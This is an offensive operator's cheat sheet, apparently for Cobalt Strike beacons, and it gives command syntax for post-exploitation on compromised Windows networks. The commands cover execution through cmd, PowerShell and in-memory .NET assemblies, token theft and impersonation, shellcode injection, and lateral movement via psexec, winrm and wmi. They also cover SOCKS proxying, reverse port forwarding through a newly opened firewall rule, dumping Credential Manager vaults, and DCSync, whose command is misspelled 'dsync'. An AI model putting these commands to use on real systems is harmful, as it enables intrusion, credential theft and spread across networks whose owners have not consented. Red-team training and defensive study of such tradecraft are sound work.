# Command execution

execute via cmd.exe

`shell <command>`

execute a command without cmd.exe

`run <command>`

Execute a command via powershell

```
powershell-import <script>
powershell <powershell command> 
```

Execute a local .NET executable as a post exploitation job. 

`execute-assembly <path to executable> <command line arguments>`


# Token impersonation

`steal_token <pid>`

When finished:

`rev2self`

`make_token <username> <password>`

## Token store

Tokens cannot be transferred between beacons.

```
token-store steal <pid>
token-store show
token-store use <token id>
token-store remove <token id>
token-store remove-all
```
When finished:

`rev2self`

# Process injection

Injects shellcode into a process. 
Need to be an elevated context to inject into processes owned by other users. 
If the process is closed the beacon is lost.

```
inject <pid> <process architecture x64> <listener name>
```

# Lateral Movement

## Jump command
```
jump <method> <target> <listener>
```

Methods:

```
psexec
psexec64
psexec_psh
winrm
winrm64
```

## Remote-exec command

```
remote-exec <method> <target> <command>
```

Methods:

```
psexec
winrm
wmi
```

WMI can only be used once per security context per beacon. To use WMI from one beacon as two different users use the spawn commands to perform the WMI execution from a different process. 


# Session passing

To spawn a session for a listener use:

`spawn <listener>`

To spawn a sesssion for a specific user use:

`spawn <domain\user> <password> <listener>`

# Socks proxy

- Only SOCKS5 supports authentication
- Might need to set `sleep` to 0 otherwise proxied tools will timeout, but this makes things noisier. 
- SOCKS4a:

`socks <port>`

- SOCKS5:

`socks <port> socks5 disableNoAuth <username> <password> enableLogging`

- Configure proxychains to use the teamserver IP and port specified

# Reverse port forward

- To create a reverse port forward to relay traffic between two hosts
- To bind port 8080 on the compromised host to the team server
- First create an allow rule through the firewall with powershell, you can also delete a rule you created. 

```
powershell New-NetFirewallRule -DisplayName "<something>" -Direction Inbound -Protocol TCP -Action Allow -LocalPort 8080
powershell Remove-NetFirewallRule -DisplayName "<as above>"
```

```
rportfwd 8080 127.0.0.1 80

```

- then target port 8080 on the compromised host from other servers to relay the traffic. 

```
http://<compromised-IP>:8080

```

# Jobs

To view jobs run `jobs`

To kill a job use `jobkill <JID>` or `kill <PID>`

# Credential manager

- To view a user's vaults:

```
run vaultcmd /list
run vaultcmd /listcreds:"<vault name>" /all 
```

# Perform DCSYNC

```
dsync <DC FQDN> <DOMAIN\USERNAME>
```
